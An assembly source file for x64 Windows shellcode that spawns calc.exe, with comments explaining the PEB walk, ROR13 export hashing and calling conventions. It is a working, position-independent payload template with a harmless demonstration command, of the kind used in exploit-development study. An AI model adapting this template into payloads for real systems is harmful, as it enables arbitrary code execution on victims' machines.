; calc_shellcode_x64.asm
; Windows x64 — spawns calc.exe
; Technique: PEB walk to find kernel32.dll base, ROR13 export-table hashing to
; resolve WinExec, RIP-relative LEA for the string (no jmp/call/pop needed in x64)
;
; Assemble:  nasm -f bin calc_shellcode_x64.asm -o calc_shellcode_x64.bin

BITS 64

%define HASH_WINEXEC  0x0E8AFE98

start:
    sub  rsp, 0x28              ; 0x20 shadow space + 8 for alignment

; ---- Step 1: Walk PEB to find kernel32.dll base --------------------------
;
; Memory layout (x64):
;   GS:0x60           -> PEB
;   PEB+0x18          -> Ldr  (PEB_LDR_DATA*)
;   Ldr+0x20          -> InMemoryOrderModuleList.Flink
;                        (points into first entry's InMemoryOrderLinks field)
;
; InMemoryOrderModuleList order (typical Win10/11 x64):
;   [0] host EXE  [1] ntdll.dll  [2] kernel32.dll
;
; LDR_DATA_TABLE_ENTRY x64 layout (offsets from structure base):
;   +0x00  InLoadOrderLinks        (16 bytes)
;   +0x10  InMemoryOrderLinks      (16 bytes)  <-- Flink chain walks here
;   +0x20  InInitOrderLinks        (16 bytes)
;   +0x30  DllBase                 (8 bytes)
;
; Since Flink lands at InMemoryOrderLinks (+0x10), DllBase = Flink + 0x20.

find_kernel32:
    mov  rax, [gs:0x60]         ; RAX = PEB
    mov  rax, [rax+0x18]        ; RAX = Ldr
    mov  rax, [rax+0x20]        ; RAX = exe's InMemoryOrderLinks (Flink of head)
    mov  rax, [rax]             ; RAX = ntdll's InMemoryOrderLinks
    mov  rbx, [rax]             ; RBX = kernel32's InMemoryOrderLinks
    mov  rbx, [rbx+0x20]        ; RBX = kernel32.dll DllBase

; ---- Step 2: Resolve WinExec from kernel32's export table ----------------
;
; Export directory location in PE (x64):
;   base + [base+0x3C]          -> IMAGE_NT_HEADERS
;   NT + 0x88                   -> DataDirectory[0].VirtualAddress (export dir RVA)
;     (0x78 for x86 — x64 OptionalHeader is larger by 0x10)

    mov  r8d, HASH_WINEXEC       ; R8D = target hash (arg to find_function)
    call find_function           ; RAX = WinExec address
    mov  r15, rax                ; stash — R15 is non-volatile, survives the call below

; ---- Step 3: Call WinExec("calc.exe", SW_SHOWNORMAL) ----------------------
;
; x64 Windows calling convention:
;   RCX = arg1 (lpCmdLine), RDX = arg2 (uCmdShow)
;   First 4 args go in registers; shadow space already reserved above.

    lea  rcx, [rel calc_str]    ; RCX = pointer to "calc.exe" (RIP-relative, no JMP/CALL trick needed)
    mov  edx, 1                  ; SW_SHOWNORMAL
    call r15                     ; WinExec("calc.exe", 1)

    ; resolve ExitThread and call it cleanly, OR:
    add  rsp, 0x28              ; rebalance stack
    ; restore RBX, R15 if doing RIP-hijack (push them at top, pop here)
    ret

; ---- find_function ---------------------------------------------------------
; in:  RBX = module base, R8D = ROR13 hash of target function name
; out: RAX = VA of function, 0 if not found
; does NOT clobber RBX or R8 (saves/restores everything it uses)

find_function:
    push rbp
    push rsi
    push rdi
    push rcx
    push rdx

    ; locate Export Directory
    mov  eax, [rbx+0x3C]        ; e_lfanew (always 32-bit RVA)
    lea  rax, [rbx+rax]         ; RAX = IMAGE_NT_HEADERS64
    mov  eax, [rax+0x88]        ; Export Directory RVA  (DataDirectory[0].VirtualAddress)
    lea  rdx, [rbx+rax]         ; RDX = Export Directory VA

    mov  ecx, [rdx+0x18]        ; ECX = NumberOfNames

.next_name:
    jecxz .not_found
    dec  ecx

    ; get pointer to name string
    mov  eax, [rdx+0x20]        ; AddressOfNames RVA
    lea  rax, [rbx+rax]         ; RAX = AddressOfNames VA
    mov  eax, [rax+rcx*4]       ; name RVA (table entry for index ECX)
    lea  rsi, [rbx+rax]         ; RSI = name string VA

    ; compute ROR13 hash of this name
    xor  edi, edi               ; EDI = running hash
.hash_char:
    movzx eax, byte [rsi]
    inc  rsi
    test al, al
    jz   .hash_done
    ror  edi, 0x0D
    add  edi, eax
    jmp  .hash_char
.hash_done:
    cmp  edi, r8d               ; match against target hash?
    jne  .next_name

    ; match — ECX holds the name index; look up ordinal, then function RVA
    mov  eax, [rdx+0x24]        ; AddressOfNameOrdinals RVA
    lea  rax, [rbx+rax]
    movzx eax, word [rax+rcx*2] ; EAX = ordinal for name index ECX

    mov  ecx, eax               ; save ordinal in ECX
    mov  eax, [rdx+0x1C]        ; AddressOfFunctions RVA
    lea  rax, [rbx+rax]
    mov  eax, [rax+rcx*4]       ; function RVA
    lea  rax, [rbx+rax]         ; RAX = function VA
    jmp  .done

.not_found:
    xor  eax, eax

.done:
    pop  rdx
    pop  rcx
    pop  rdi
    pop  rsi
    pop  rbp
    ret

calc_str: db 'calc.exe', 0